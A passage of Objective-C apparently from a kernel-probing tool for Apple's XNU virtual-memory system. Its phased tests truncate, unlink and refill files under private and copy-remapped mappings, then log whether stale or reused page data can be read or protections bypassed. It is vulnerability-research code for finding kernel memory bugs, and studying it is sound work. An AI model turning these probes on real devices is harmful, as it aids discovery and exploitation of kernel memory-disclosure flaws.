                            makeEntryFn(mach_task_self(), &p4ShSz, (memory_object_offset_t)(uintptr_t)p4Priv, VM_PROT_READ | 0x400000, &p4ShEnt, MACH_PORT_NULL) : KERN_INVALID_ARGUMENT;
                        kern_return_t p4CpMk = (makeEntryFn && p4Priv != MAP_FAILED) ?
                            makeEntryFn(mach_task_self(), &p4CpSz, (memory_object_offset_t)(uintptr_t)p4Priv, VM_PROT_READ | 0x200000, &p4CpEnt, MACH_PORT_NULL) : KERN_INVALID_ARGUMENT;
                        vm_address_t p4ShVa = 0, p4CpVa = 0;
                        kern_return_t p4ShMap = (vmMapFn && p4ShEnt != MACH_PORT_NULL) ?
                            vmMapFn(mach_task_self(), &p4ShVa, ps * 4, 0, VM_FLAGS_ANYWHERE, p4ShEnt, 0, TRUE, VM_PROT_READ, VM_PROT_READ, VM_INHERIT_NONE) : KERN_INVALID_ARGUMENT;
                        kern_return_t p4CpMap = (vmMapFn && p4CpEnt != MACH_PORT_NULL) ?
                            vmMapFn(mach_task_self(), &p4CpVa, ps * 4, 0, VM_FLAGS_ANYWHERE, p4CpEnt, 0, TRUE, VM_PROT_READ, VM_PROT_READ, VM_INHERIT_NONE) : KERN_INVALID_ARGUMENT;
                        uint8_t bSh3 = 0, bCp3 = 0;
                        kern_return_t rdSh3 = (p4ShMap == KERN_SUCCESS && p4ShVa) ?
                            vm_read_overwrite(mach_task_self(), p4ShVa + ps * 3, 1, (vm_address_t)&bSh3, &gotSz) : KERN_INVALID_ARGUMENT;
                        kern_return_t rdCp3 = (p4CpMap == KERN_SUCCESS && p4CpVa) ?
                            vm_read_overwrite(mach_task_self(), p4CpVa + ps * 3, 1, (vm_address_t)&bCp3, &gotSz) : KERN_INVALID_ARGUMENT;
                        [report appendFormat:@"  fileSnap4pLazy(trunc1=%d,mcPre=%02x,%02x,%02x,%02x,mcPost=%02x,%02x,%02x,%02x): rd=[%x:%02x,%x:%02x,%x:%02x,%x:%02x] entSh=(0x%x,0x%x,0x%x:%02x) entCp=(0x%x,0x%x,0x%x:%02x)\n",
                         p4Trunc, p4McPre[0], p4McPre[1], p4McPre[2], p4McPre[3],
                         p4McPost[0], p4McPost[1], p4McPost[2], p4McPost[3],
                         kr4[0], b4[0], kr4[1], b4[1], kr4[2], b4[2], kr4[3], b4[3],
                         p4ShMk, p4ShMap, rdSh3, bSh3, p4CpMk, p4CpMap, rdCp3, bCp3];
                        if (p4ShVa) vm_deallocate(mach_task_self(), p4ShVa, ps * 4);
                        if (p4CpVa) vm_deallocate(mach_task_self(), p4CpVa, ps * 4);
                        if (p4ShEnt != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), p4ShEnt);
                        if (p4CpEnt != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), p4CpEnt);
                        if (p4Priv != MAP_FAILED) munmap(p4Priv, ps * 4);
                    }
                    if (rfd5 >= 0) close(rfd5);
                    if (tfd5 >= 0) close(tfd5);
                    unlink(snapPath5.fileSystemRepresentation);
                }

                // Phase 2C.6a: Fault ONLY AFTER ftruncate(0) + unlink + 0xEE block reuse (via pipe write / mlock / vm_read_overwrite)
                [KPLog.shared setBreadcrumb:@"kernel:phase2c6_tbf"];
                [KPLog.shared append:@"[kernel.mitigations] Phase 2C.6 fileSnapTruncBeforeFault start"];
                NSString *snapPath6 = [NSTemporaryDirectory() stringByAppendingPathComponent:[NSString stringWithFormat:@"kp5_snap_tbf_%d.bin", getpid()]];
                int wfd6 = open(snapPath6.fileSystemRepresentation, O_RDWR | O_CREAT | O_TRUNC, 0600);
                if (wfd6 >= 0) {
                    fcntl(wfd6, F_NOCACHE, 1);
                    ssize_t w60 = write(wfd6, buf0, ps);
                    ssize_t w61 = write(wfd6, buf1, ps);
                    fsync(wfd6);
                    close(wfd6);
                    int rfd6 = open(snapPath6.fileSystemRepresentation, O_RDONLY);
                    int tfd6 = open(snapPath6.fileSystemRepresentation, O_RDWR);
                    if (rfd6 >= 0 && tfd6 >= 0 && w60 == (ssize_t)ps && w61 == (ssize_t)ps) {
                        fcntl(rfd6, F_NOCACHE, 1);
                        void *tbfPriv = mmap(NULL, ps * 2, PROT_READ, MAP_PRIVATE, rfd6, 0);
                        uint8_t tbfMc0[2] = {0xff, 0xff}, tbfMc1[2] = {0xff, 0xff};
                        if (tbfPriv != MAP_FAILED) {
                            msync(tbfPriv, ps * 2, MS_INVALIDATE);
                            madvise(tbfPriv, ps * 2, MADV_DONTNEED);
                            if (mcFn3) mcFn3(tbfPriv, ps * 2, (char *)tbfMc0);
                        }
                        int tbfTrunc = ftruncate(tfd6, 0);
                        close(rfd6); rfd6 = -1;
                        close(tfd6); tfd6 = -1;
                        int tbfUnl = unlink(snapPath6.fileSystemRepresentation);
                        NSMutableArray<NSString *> *fillPaths = [NSMutableArray array];
                        uint8_t *eeBuf = (uint8_t *)malloc(ps * 4);
                        if (eeBuf) {
                            memset(eeBuf, 0xEE, ps * 4);
                            for (int fi = 0; fi < 4; fi++) {
                                NSString *fp = [NSTemporaryDirectory() stringByAppendingPathComponent:[NSString stringWithFormat:@"kp5_snap_fill6_%d_%d.bin", getpid(), fi]];
                                int ffd6 = open(fp.fileSystemRepresentation, O_RDWR | O_CREAT | O_TRUNC, 0600);
                                if (ffd6 >= 0) {
                                    fcntl(ffd6, F_NOCACHE, 1);
                                    write(ffd6, eeBuf, ps * 4);
                                    fsync(ffd6);
                                    close(ffd6);
                                    [fillPaths addObject:fp];
                                }
                            }
                            free(eeBuf);
                        }
                        int pfd[2] = {-1, -1};
                        ssize_t pipeWr = -1; int pipeErr = 0; uint8_t pipeByte = 0;
                        if (tbfPriv != MAP_FAILED && pipe(pfd) == 0) {
                            fcntl(pfd[0], F_SETFL, O_NONBLOCK);
                            fcntl(pfd[1], F_SETFL, O_NONBLOCK);
                            pipeWr = write(pfd[1], (const uint8_t *)tbfPriv + ps, 16);
                            if (pipeWr < 0) pipeErr = errno;
                            if (pipeWr > 0) read(pfd[0], &pipeByte, 1);
                            close(pfd[0]); close(pfd[1]);
                        }
                        int mlRc = (tbfPriv != MAP_FAILED) ? mlock((const uint8_t *)tbfPriv + ps, ps) : -1;
                        int mlErr = (mlRc == 0) ? 0 : errno;
                        if (mlRc == 0) munlock((const uint8_t *)tbfPriv + ps, ps);
                        uint8_t tbfByte = 0;
                        kern_return_t tbfRd = (tbfPriv != MAP_FAILED) ?
                            vm_read_overwrite(mach_task_self(), (vm_address_t)tbfPriv + ps, 1, (vm_address_t)&tbfByte, &gotSz) : KERN_INVALID_ARGUMENT;
                        if (mcFn3 && tbfPriv != MAP_FAILED) mcFn3(tbfPriv, ps * 2, (char *)tbfMc1);
                        [report appendFormat:@"  fileSnapTruncBeforeFault(trunc0=%d,unl=%d,mc=%02x,%02x->%02x,%02x): pipe=(%zd,e=%d,b=0x%02x) mlock=(%d,e=%d) vmRd=(0x%x:0x%02x)\n",
                         tbfTrunc, tbfUnl, tbfMc0[0], tbfMc0[1], tbfMc1[0], tbfMc1[1],
                         pipeWr, pipeErr, pipeByte, mlRc, mlErr, tbfRd, tbfByte];
                        for (NSString *fp in fillPaths) unlink(fp.fileSystemRepresentation);
                        if (tbfPriv != MAP_FAILED) munmap(tbfPriv, ps * 2);
                    }
                    if (rfd6 >= 0) close(rfd6);
                    if (tfd6 >= 0) close(tfd6);
                    unlink(snapPath6.fileSystemRepresentation);
                }

                // Phase 2C.6b: ftruncate(0) + pwrite(0xDD) into SAME file before faulting MAP_PRIVATE copy
                NSString *snapPath7 = [NSTemporaryDirectory() stringByAppendingPathComponent:[NSString stringWithFormat:@"kp5_snap_rw_%d.bin", getpid()]];
                int wfd7 = open(snapPath7.fileSystemRepresentation, O_RDWR | O_CREAT | O_TRUNC, 0600);
                if (wfd7 >= 0) {
                    fcntl(wfd7, F_NOCACHE, 1);
                    ssize_t w70 = write(wfd7, buf0, ps);
                    ssize_t w71 = write(wfd7, buf1, ps);
                    fsync(wfd7);
                    close(wfd7);
                    int rfd7 = open(snapPath7.fileSystemRepresentation, O_RDONLY);
                    int tfd7 = open(snapPath7.fileSystemRepresentation, O_RDWR);
                    if (rfd7 >= 0 && tfd7 >= 0 && w70 == (ssize_t)ps && w71 == (ssize_t)ps) {
                        fcntl(rfd7, F_NOCACHE, 1);
                        void *rwPriv = mmap(NULL, ps * 2, PROT_READ, MAP_PRIVATE, rfd7, 0);
                        int rwTrunc = ftruncate(tfd7, 0);
                        uint8_t *ddBuf = (uint8_t *)malloc(ps * 2);
                        ssize_t rwPwr = -1;
                        if (ddBuf) {
                            memset(ddBuf, 0xDD, ps * 2);
                            rwPwr = pwrite(tfd7, ddBuf, ps * 2, 0);
                            fsync(tfd7);
                            free(ddBuf);
                        }
                        uint8_t rwB0 = 0, rwB1 = 0;
                        kern_return_t rwRd0 = (rwPriv != MAP_FAILED) ?
                            vm_read_overwrite(mach_task_self(), (vm_address_t)rwPriv, 1, (vm_address_t)&rwB0, &gotSz) : KERN_INVALID_ARGUMENT;
                        kern_return_t rwRd1 = (rwPriv != MAP_FAILED) ?
                            vm_read_overwrite(mach_task_self(), (vm_address_t)rwPriv + ps, 1, (vm_address_t)&rwB1, &gotSz) : KERN_INVALID_ARGUMENT;
                        int pfd7[2] = {-1, -1}; ssize_t p7Wr = -1; int p7Err = 0; uint8_t p7Byte = 0;
                        if (rwPriv != MAP_FAILED && pipe(pfd7) == 0) {
                            fcntl(pfd7[0], F_SETFL, O_NONBLOCK);
                            fcntl(pfd7[1], F_SETFL, O_NONBLOCK);
                            p7Wr = write(pfd7[1], (const uint8_t *)rwPriv + ps, 16);
                            if (p7Wr < 0) p7Err = errno;
                            if (p7Wr > 0) read(pfd7[0], &p7Byte, 1);
                            close(pfd7[0]); close(pfd7[1]);
                        }
                        [report appendFormat:@"  fileSnapTruncRewrite(trunc0=%d,pwr=%zd): p0=(0x%x:0x%02x) p1=(0x%x:0x%02x) pipe=(%zd,e=%d,b=0x%02x)\n",
                         rwTrunc, rwPwr, rwRd0, rwB0, rwRd1, rwB1, p7Wr, p7Err, p7Byte];
                        if (rwPriv != MAP_FAILED) munmap(rwPriv, ps * 2);
                    }
                    if (rfd7 >= 0) close(rfd7);
                    if (tfd7 >= 0) close(tfd7);
                    unlink(snapPath7.fileSystemRepresentation);
                }

                // Phase 2C.6c: 1-page file overmapped to 4 pages (mmap > EOF) + vm_remap(COPY) + memory_entry(COPY)
                NSString *snapPath8 = [NSTemporaryDirectory() stringByAppendingPathComponent:[NSString stringWithFormat:@"kp5_snap_over_%d.bin", getpid()]];
                int wfd8 = open(snapPath8.fileSystemRepresentation, O_RDWR | O_CREAT | O_TRUNC, 0600);
                if (wfd8 >= 0) {
                    uint8_t *p1Buf = (uint8_t *)malloc(ps);
                    ssize_t w8 = -1;
                    if (p1Buf) {
                        memset(p1Buf, 0x5A, ps);
                        w8 = write(wfd8, p1Buf, ps);
                        fsync(wfd8);
                        free(p1Buf);
                    }
                    close(wfd8);
                    int rfd8 = open(snapPath8.fileSystemRepresentation, O_RDONLY);
                    if (rfd8 >= 0 && w8 == (ssize_t)ps) {
                        void *ovPriv = mmap(NULL, ps * 4, PROT_READ, MAP_PRIVATE, rfd8, 0);
                        vm_address_t ovRem = 0; vm_prot_t ovCur = 0, ovMax = 0;
                        kern_return_t ovRemKr = (ovPriv != MAP_FAILED) ?
                            vm_remap(mach_task_self(), &ovRem, ps * 4, 0, VM_FLAGS_ANYWHERE,
                                     mach_task_self(), (vm_address_t)ovPriv, TRUE, &ovCur, &ovMax, VM_INHERIT_COPY) : KERN_INVALID_ARGUMENT;
                        mach_port_t ovEnt = MACH_PORT_NULL; memory_object_size_t ovEntSz = ps * 4;
                        kern_return_t ovMk = (makeEntryFn && ovPriv != MAP_FAILED) ?
                            makeEntryFn(mach_task_self(), &ovEntSz, (memory_object_offset_t)(uintptr_t)ovPriv, VM_PROT_READ | 0x200000, &ovEnt, MACH_PORT_NULL) : KERN_INVALID_ARGUMENT;
                        vm_address_t ovMapEnt = 0;
                        kern_return_t ovMapKr = (ovMk == KERN_SUCCESS && ovEnt != MACH_PORT_NULL) ?
                            vm_map(mach_task_self(), &ovMapEnt, ps * 4, 0, VM_FLAGS_ANYWHERE, ovEnt, 0, FALSE, VM_PROT_READ, VM_PROT_READ, VM_INHERIT_NONE) : KERN_INVALID_ARGUMENT;
                        uint8_t ovB0 = 0, ovB1 = 0, remB1 = 0, entB1 = 0;
                        kern_return_t ovRd0 = (ovPriv != MAP_FAILED) ?
                            vm_read_overwrite(mach_task_self(), (vm_address_t)ovPriv, 1, (vm_address_t)&ovB0, &gotSz) : KERN_INVALID_ARGUMENT;
                        kern_return_t ovRd1 = (ovPriv != MAP_FAILED) ?
                            vm_read_overwrite(mach_task_self(), (vm_address_t)ovPriv + ps, 1, (vm_address_t)&ovB1, &gotSz) : KERN_INVALID_ARGUMENT;
                        kern_return_t remRd1 = (ovRemKr == KERN_SUCCESS && ovRem) ?
                            vm_read_overwrite(mach_task_self(), ovRem + ps, 1, (vm_address_t)&remB1, &gotSz) : KERN_INVALID_ARGUMENT;
                        kern_return_t entRd1 = (ovMapKr == KERN_SUCCESS && ovMapEnt) ?
                            vm_read_overwrite(mach_task_self(), ovMapEnt + ps, 1, (vm_address_t)&entB1, &gotSz) : KERN_INVALID_ARGUMENT;
                        [report appendFormat:@"  fileSnapOvermapEOF(1p->4p): p0=(0x%x:0x%02x) p1=(0x%x:0x%02x) rem=(0x%x,p1=0x%x:0x%02x) entCopy=(0x%x,sz=0x%llx,map=0x%x,p1=0x%x:0x%02x)\n",
                         ovRd0, ovB0, ovRd1, ovB1, ovRemKr, remRd1, remB1, ovMk, (unsigned long long)ovEntSz, ovMapKr, entRd1, entB1];
                        if (ovMapEnt) vm_deallocate(mach_task_self(), ovMapEnt, ps * 4);
                        if (ovEnt != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), ovEnt);
                        if (ovRem) vm_deallocate(mach_task_self(), ovRem, ps * 4);
                        if (ovPriv != MAP_FAILED) munmap(ovPriv, ps * 4);
                    }
                    if (rfd8 >= 0) close(rfd8);
                    unlink(snapPath8.fileSystemRepresentation);
                }

                // Phase 2C.6d: 2-page file overmapped to 4 pages -> vm_remap(COPY) + entry(COPY) BEFORE ftruncate(ps) -> vm_fault_page via pipe/mlock/vm_read (27.3b2 target)
                NSString *snapPath8d = [NSTemporaryDirectory() stringByAppendingPathComponent:[NSString stringWithFormat:@"kp5_snap_bcopy_%d.bin", getpid()]];
                int wfd8d = open(snapPath8d.fileSystemRepresentation, O_RDWR | O_CREAT | O_TRUNC, 0600);
                if (wfd8d >= 0) {
                    fcntl(wfd8d, F_NOCACHE, 1);
                    void *p2Buf = malloc(ps * 2);
                    ssize_t w8d = -1;
                    if (p2Buf) {
                        memset(p2Buf, 0x61, ps);
                        memset((uint8_t *)p2Buf + ps, 0x62, ps);
                        w8d = write(wfd8d, p2Buf, ps * 2);
                        fsync(wfd8d);
                        free(p2Buf);
                    }
                    close(wfd8d);
                    int rfd8d = open(snapPath8d.fileSystemRepresentation, O_RDONLY);
                    int tfd8d = open(snapPath8d.fileSystemRepresentation, O_RDWR);
                    if (rfd8d >= 0 && tfd8d >= 0 && w8d == (ssize_t)(ps * 2)) {
                        fcntl(rfd8d, F_NOCACHE, 1);
                        void *bcPriv = mmap(NULL, ps * 4, PROT_READ, MAP_PRIVATE, rfd8d, 0);
                        vm_address_t bcRem = 0; vm_prot_t bcCur = 0, bcMax = 0;
                        kern_return_t bcRemKr = (bcPriv != MAP_FAILED) ?
                            vm_remap(mach_task_self(), &bcRem, ps * 4, 0, VM_FLAGS_ANYWHERE,
                                     mach_task_self(), (vm_address_t)bcPriv, TRUE, &bcCur, &bcMax, VM_INHERIT_NONE) : KERN_INVALID_ARGUMENT;
                        int bcTrunc = ftruncate(tfd8d, (off_t)ps);
                        uint8_t bcB0 = 0, bcB1 = 0, bcB2 = 0;
                        kern_return_t bcRd0 = (bcRemKr == KERN_SUCCESS && bcRem) ?
                            vm_read_overwrite(mach_task_self(), bcRem, 1, (vm_address_t)&bcB0, &gotSz) : KERN_INVALID_ARGUMENT;
                        kern_return_t bcRd1 = (bcRemKr == KERN_SUCCESS && bcRem) ?
                            vm_read_overwrite(mach_task_self(), bcRem + ps, 1, (vm_address_t)&bcB1, &gotSz) : KERN_INVALID_ARGUMENT;
                        kern_return_t bcRd2 = (bcRemKr == KERN_SUCCESS && bcRem) ?
                            vm_read_overwrite(mach_task_self(), bcRem + ps * 2, 1, (vm_address_t)&bcB2, &gotSz) : KERN_INVALID_ARGUMENT;
                        int bcMl1 = (bcRemKr == KERN_SUCCESS && bcRem) ? mlock((const void *)(bcRem + ps), ps) : -1;
                        int bcMlErr = (bcMl1 == 0) ? 0 : errno;
                        if (bcMl1 == 0) munlock((const void *)(bcRem + ps), ps);
                        int bcPipe[2] = {-1, -1};
                        ssize_t bcPW = -1; int bcPErr = 0;
                        if (bcRemKr == KERN_SUCCESS && bcRem && pipe(bcPipe) == 0) {
                            errno = 0;
                            bcPW = write(bcPipe[1], (const void *)(bcRem + ps), 16);
                            bcPErr = (bcPW >= 0) ? 0 : errno;
                            close(bcPipe[0]);
                            close(bcPipe[1]);
                        }
                        [report appendFormat:@"  fileSnapBeyondCopy(2p->4p,tr1=%d): rem=0x%x p0=(0x%x:0x%02x) p1=(0x%x:0x%02x) p2=(0x%x:0x%02x) ml1=%d(%d) pipe=%zd(%d)\n",
                         bcTrunc, bcRemKr, bcRd0, bcB0, bcRd1, bcB1, bcRd2, bcB2, bcMl1, bcMlErr, bcPW, bcPErr];
                        // Truncate backing file to 0 bytes and verify copy-mapped pages remain isolated or fault
                        int bcTrunc0 = ftruncate(tfd8d, 0);
                        uint8_t tzB0 = 0, tzB1 = 0;
                        kern_return_t tzRd0 = (bcRemKr == KERN_SUCCESS && bcRem) ?
                            vm_read_overwrite(mach_task_self(), bcRem, 1, (vm_address_t)&tzB0, &gotSz) : KERN_INVALID_ARGUMENT;
                        kern_return_t tzRd1 = (bcRemKr == KERN_SUCCESS && bcRem) ?
                            vm_read_overwrite(mach_task_self(), bcRem + ps, 1, (vm_address_t)&tzB1, &gotSz) : KERN_INVALID_ARGUMENT;
                        int tzPipe[2] = {-1, -1};
                        ssize_t tzPW = -1; int tzPErr = 0;
                        if (bcRemKr == KERN_SUCCESS && bcRem && pipe(tzPipe) == 0) {
                            errno = 0;
                            tzPW = write(tzPipe[1], (const void *)bcRem, 16);
                            tzPErr = (tzPW >= 0) ? 0 : errno;
                            close(tzPipe[0]);
                            close(tzPipe[1]);
                        }
                        [report appendFormat:@"  fileSnapTruncZeroCopy(tr0=%d): p0=(0x%x:0x%02x) p1=(0x%x:0x%02x) pipe0=%zd(%d)\n",
                         bcTrunc0, tzRd0, tzB0, tzRd1, tzB1, tzPW, tzPErr];
                        // Fresh pre-fault ftruncate(0) on an isolated file right after vm_remap(COPY=TRUE), before any page fault
                        NSString *snapPath8e = [NSTemporaryDirectory() stringByAppendingPathComponent:[NSString stringWithFormat:@"kp5_snap_pfz_%d.bin", getpid()]];
                        int wfd8e = open(snapPath8e.fileSystemRepresentation, O_RDWR | O_CREAT | O_TRUNC, 0600);
                        if (wfd8e >= 0) {
                            fcntl(wfd8e, F_NOCACHE, 1);
                            void *pfFill = malloc(ps * 2);
                            ssize_t w8e = -1;
                            if (pfFill) {
                                memset(pfFill, 0x61, ps);
                                memset((uint8_t *)pfFill + ps, 0x62, ps);
                                w8e = write(wfd8e, pfFill, ps * 2);
                                fsync(wfd8e);
                                free(pfFill);
                            }
                            close(wfd8e);
                            int rfd8e = open(snapPath8e.fileSystemRepresentation, O_RDONLY);
                            int tfd8e = open(snapPath8e.fileSystemRepresentation, O_RDWR);
                            if (rfd8e >= 0 && tfd8e >= 0 && w8e == (ssize_t)(ps * 2)) {
                                fcntl(rfd8e, F_NOCACHE, 1);
                                void *pfPriv = mmap(NULL, ps * 4, PROT_READ, MAP_PRIVATE, rfd8e, 0);
                                if (pfPriv != MAP_FAILED) {
                                    vm_address_t pfRem = 0; vm_prot_t pfCur = 0, pfMax = 0;
                                    kern_return_t pfRemKr = vm_remap(mach_task_self(), &pfRem, ps * 4, 0, VM_FLAGS_ANYWHERE,
                                                                     mach_task_self(), (vm_address_t)pfPriv, TRUE, &pfCur, &pfMax, VM_INHERIT_NONE);
                                    int pfTrunc = ftruncate(tfd8e, 0);
                                    uint8_t pfB0 = 0, pfB1 = 0;
                                    kern_return_t pfRd0 = (pfRemKr == KERN_SUCCESS && pfRem) ?
                                        vm_read_overwrite(mach_task_self(), pfRem, 1, (vm_address_t)&pfB0, &gotSz) : KERN_INVALID_ARGUMENT;
                                    kern_return_t pfRd1 = (pfRemKr == KERN_SUCCESS && pfRem) ?
                                        vm_read_overwrite(mach_task_self(), pfRem + ps, 1, (vm_address_t)&pfB1, &gotSz) : KERN_INVALID_ARGUMENT;
                                    int pfMl = (pfRemKr == KERN_SUCCESS && pfRem) ? mlock((const void *)pfRem, ps) : -1;
                                    int pfMlErr = (pfMl == 0) ? 0 : errno;
                                    if (pfMl == 0) munlock((const void *)pfRem, ps);
                                    int pfPipe[2] = {-1, -1}; ssize_t pfPW = -1; int pfPErr = 0;
                                    if (pfRemKr == KERN_SUCCESS && pfRem && pipe(pfPipe) == 0) {
                                        errno = 0;
                                        pfPW = write(pfPipe[1], (const void *)pfRem, 16);
                                        pfPErr = (pfPW >= 0) ? 0 : errno;
                                        close(pfPipe[0]); close(pfPipe[1]);
                                    }
                                    [report appendFormat:@"  fileSnapPreFaultZero(tr0=%d): rem=0x%x p0=(0x%x:0x%02x) p1=(0x%x:0x%02x) ml=%d(%d) pipe=%zd(%d)\n",
                                     pfTrunc, pfRemKr, pfRd0, pfB0, pfRd1, pfB1, pfMl, pfMlErr, pfPW, pfPErr];
                                    if (pfRem) vm_deallocate(mach_task_self(), pfRem, ps * 4);
                                    munmap(pfPriv, ps * 4);
                                }
                            }
                            if (rfd8e >= 0) close(rfd8e);
                            if (tfd8e >= 0) close(tfd8e);
                            unlink(snapPath8e.fileSystemRepresentation);
                        }
                        if (bcRem) vm_deallocate(mach_task_self(), bcRem, ps * 4);
                        if (bcPriv != MAP_FAILED) munmap(bcPriv, ps * 4);
                    }
                    if (rfd8d >= 0) close(rfd8d);
                    if (tfd8d >= 0) close(tfd8d);
                    unlink(snapPath8d.fileSystemRepresentation);
                }

                // Phase 2C.7: Shared memory entry + vm_remap protection boundary (27.0->27.2 vm_protect_privileged / VM entry lock)
                vm_address_t slBase = 0;
                if (vm_allocate(mach_task_self(), &slBase, ps * 2, VM_FLAGS_ANYWHERE) == KERN_SUCCESS) {
                    memset((void *)slBase, 0x3A, ps);
                    memset((void *)(slBase + ps), 0x4B, ps);
                    mach_port_t slEnt = MACH_PORT_NULL;
                    memory_object_size_t slSz = ps * 2;
                    kern_return_t slMk = makeEntryFn ? makeEntryFn(mach_task_self(), &slSz, (memory_object_offset_t)slBase,
                                                                   VM_PROT_READ | VM_PROT_WRITE | 0x400000, &slEnt, MACH_PORT_NULL) : KERN_INVALID_ARGUMENT;
                    vm_address_t slMap = 0;
                    kern_return_t slMapKr = (vmMapFn && slEnt != MACH_PORT_NULL) ?
                        vmMapFn(mach_task_self(), &slMap, ps * 2, 0, VM_FLAGS_ANYWHERE, slEnt, 0, FALSE,
                                VM_PROT_READ, VM_PROT_READ | VM_PROT_WRITE, VM_INHERIT_SHARE) : KERN_INVALID_ARGUMENT;
                    kern_return_t slProtWr = (slMapKr == KERN_SUCCESS && slMap) ?
                        vm_protect(mach_task_self(), slMap, ps * 2, FALSE, VM_PROT_READ | VM_PROT_WRITE) : KERN_INVALID_ARGUMENT;
                    vm_address_t slRem = 0; vm_prot_t slRC = 0, slRM = 0;
                    kern_return_t slRemKr = (slMapKr == KERN_SUCCESS && slMap) ?
                        vm_remap(mach_task_self(), &slRem, ps * 2, 0, VM_FLAGS_ANYWHERE,
                                 mach_task_self(), slMap, FALSE, &slRC, &slRM, VM_INHERIT_SHARE) : KERN_INVALID_ARGUMENT;
                    kern_return_t slProtCp = (slRemKr == KERN_SUCCESS && slRem) ?
                        vm_protect(mach_task_self(), slRem, ps, FALSE, VM_PROT_READ | VM_PROT_WRITE | VM_PROT_COPY) : KERN_INVALID_ARGUMENT;
                    uint8_t slW = 0x7E, slB0 = 0;
                    kern_return_t slWrKr = (slProtCp == KERN_SUCCESS && slRem) ?
                        vm_write(mach_task_self(), slRem, (vm_offset_t)&slW, 1) : KERN_INVALID_ARGUMENT;
                    vm_size_t slGot = 0;
                    kern_return_t slRd0 = vm_read_overwrite(mach_task_self(), slBase, 1, (vm_address_t)&slB0, &slGot);
                    [report appendFormat:@"  vmSharedEntryLock: mk=0x%x map=0x%x protRW=0x%x rem=0x%x(c=0x%x/m=0x%x) protCp=0x%x wr=0x%x base=(0x%x:0x%02x)\n",
                     slMk, slMapKr, slProtWr, slRemKr, slRC, slRM, slProtCp, slWrKr, slRd0, slB0];
                    if (slRem) vm_deallocate(mach_task_self(), slRem, ps * 2);
                    if (slMap) vm_deallocate(mach_task_self(), slMap, ps * 2);
                    if (slEnt != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), slEnt);
                    vm_deallocate(mach_task_self(), slBase, ps * 2);
                }

                // Phase 2C.8: vnode_pager / vm_fault_page boundary probes (evict before fault, trunc->regrow, VM_PROT_COPY)
#ifndef VM_PROT_COPY
#define KP_VM_PROT_COPY 0x10
#else
#define KP_VM_PROT_COPY VM_PROT_COPY
#endif
                // 2C.8a: F_NOCACHE MAP_PRIVATE -> trunc(0)+fsync+msync(MS_INVALIDATE)+madvise(MADV_DONTNEED) BEFORE fault + unlink + pipe copyin
                {
                    NSString *evPath = [NSTemporaryDirectory() stringByAppendingPathComponent:[NSString stringWithFormat:@"kp5_evict_%d.bin", getpid()]];
                    int ewfd = open(evPath.fileSystemRepresentation, O_RDWR | O_CREAT | O_TRUNC, 0600);
                    if (ewfd >= 0) {
                        fcntl(ewfd, F_NOCACHE, 1);
                        ssize_t ew0 = write(ewfd, buf0, ps);
                        ssize_t ew1 = write(ewfd, buf1, ps);
                        fsync(ewfd);
                        close(ewfd);
                        int erfd = open(evPath.fileSystemRepresentation, O_RDONLY);
                        int etfd = open(evPath.fileSystemRepresentation, O_RDWR);
                        if (erfd >= 0 && etfd >= 0 && ew0 == (ssize_t)ps && ew1 == (ssize_t)ps) {
                            fcntl(erfd, F_NOCACHE, 1);
                            fcntl(etfd, F_NOCACHE, 1);
                            void *evVa = mmap(NULL, ps * 2, PROT_READ | PROT_WRITE, MAP_PRIVATE, erfd, 0);
                            uint8_t evMc0[2] = {0xff, 0xff}, evMc1[2] = {0xff, 0xff}, evMc2[2] = {0xff, 0xff};
                            if (mcFn3 && evVa != MAP_FAILED) mcFn3(evVa, ps * 2, (char *)evMc0);
                            int evTr = ftruncate(etfd, 0);
                            int evFs = fsync(etfd);
                            int evMs = (evVa != MAP_FAILED) ? msync(evVa, ps * 2, MS_INVALIDATE) : -1;
                            int evMa = (evVa != MAP_FAILED) ? madvise(evVa, ps * 2, MADV_DONTNEED) : -1;
                            if (mcFn3 && evVa != MAP_FAILED) mcFn3(evVa, ps * 2, (char *)evMc1);
                            int evUnl = unlink(evPath.fileSystemRepresentation);
                            NSMutableArray<NSString *> *evFillPaths = [NSMutableArray array];
                            uint8_t *evFillBuf = malloc(ps * 2);
                            if (evFillBuf) {
                                memset(evFillBuf, 0xEE, ps * 2);
                                for (int fi = 0; fi < 4; fi++) {
                                    NSString *fp = [NSTemporaryDirectory() stringByAppendingPathComponent:[NSString stringWithFormat:@"kp5_evfill_%d_%d.bin", getpid(), fi]];
                                    int ffd = open(fp.fileSystemRepresentation, O_RDWR | O_CREAT | O_TRUNC, 0600);
                                    if (ffd >= 0) {
                                        fcntl(ffd, F_NOCACHE, 1);
                                        (void)write(ffd, evFillBuf, ps * 2);
                                        fsync(ffd);
                                        close(ffd);
                                        [evFillPaths addObject:fp];
                                    }
                                }
                                free(evFillBuf);
                            }
                            int pfd[2] = {-1, -1};
                            ssize_t pipeWr = -99, pipeRd = -99;
                            int pipeErr = 0;
                            uint8_t pipeBytes[16] = {0};
                            if (evVa != MAP_FAILED && pipe(pfd) == 0) {
                                pipeWr = write(pfd[1], (const uint8_t *)evVa + ps, sizeof(pipeBytes));
                                if (pipeWr < 0) pipeErr = errno;
                                else if (pipeWr > 0) pipeRd = read(pfd[0], pipeBytes, (size_t)pipeWr);
                                close(pfd[0]);
                                close(pfd[1]);
                            }
                            uint8_t evB0 = 0, evB1 = 0;
                            vm_size_t evGot = 0;
                            kern_return_t evRd0 = (evVa != MAP_FAILED) ? vm_read_overwrite(mach_task_self(), (vm_address_t)evVa, 1, (vm_address_t)&evB0, &evGot) : KERN_INVALID_ARGUMENT;
                            kern_return_t evRd1 = (evVa != MAP_FAILED) ? vm_read_overwrite(mach_task_self(), (vm_address_t)evVa + ps, 1, (vm_address_t)&evB1, &evGot) : KERN_INVALID_ARGUMENT;
                            if (mcFn3 && evVa != MAP_FAILED) mcFn3(evVa, ps * 2, (char *)evMc2);
                            [report appendFormat:@"  fileSnapEvictBeforeFault(tr=%d,fs=%d,ms=%d,ma=%d,unl=%d,mc=%02x,%02x->%02x,%02x->%02x,%02x): pipe=%ld(err=%d,rd=%ld,b0=0x%02x) p0=(0x%x:0x%02x) p1=(0x%x:0x%02x)\n",
                             evTr, evFs, evMs, evMa, evUnl,
                             evMc0[0], evMc0[1], evMc1[0], evMc1[1], evMc2[0], evMc2[1],
                             (long)pipeWr, pipeErr, (long)pipeRd, pipeBytes[0], evRd0, evB0, evRd1, evB1];
                            for (NSString *fp in evFillPaths) unlink(fp.fileSystemRepresentation);
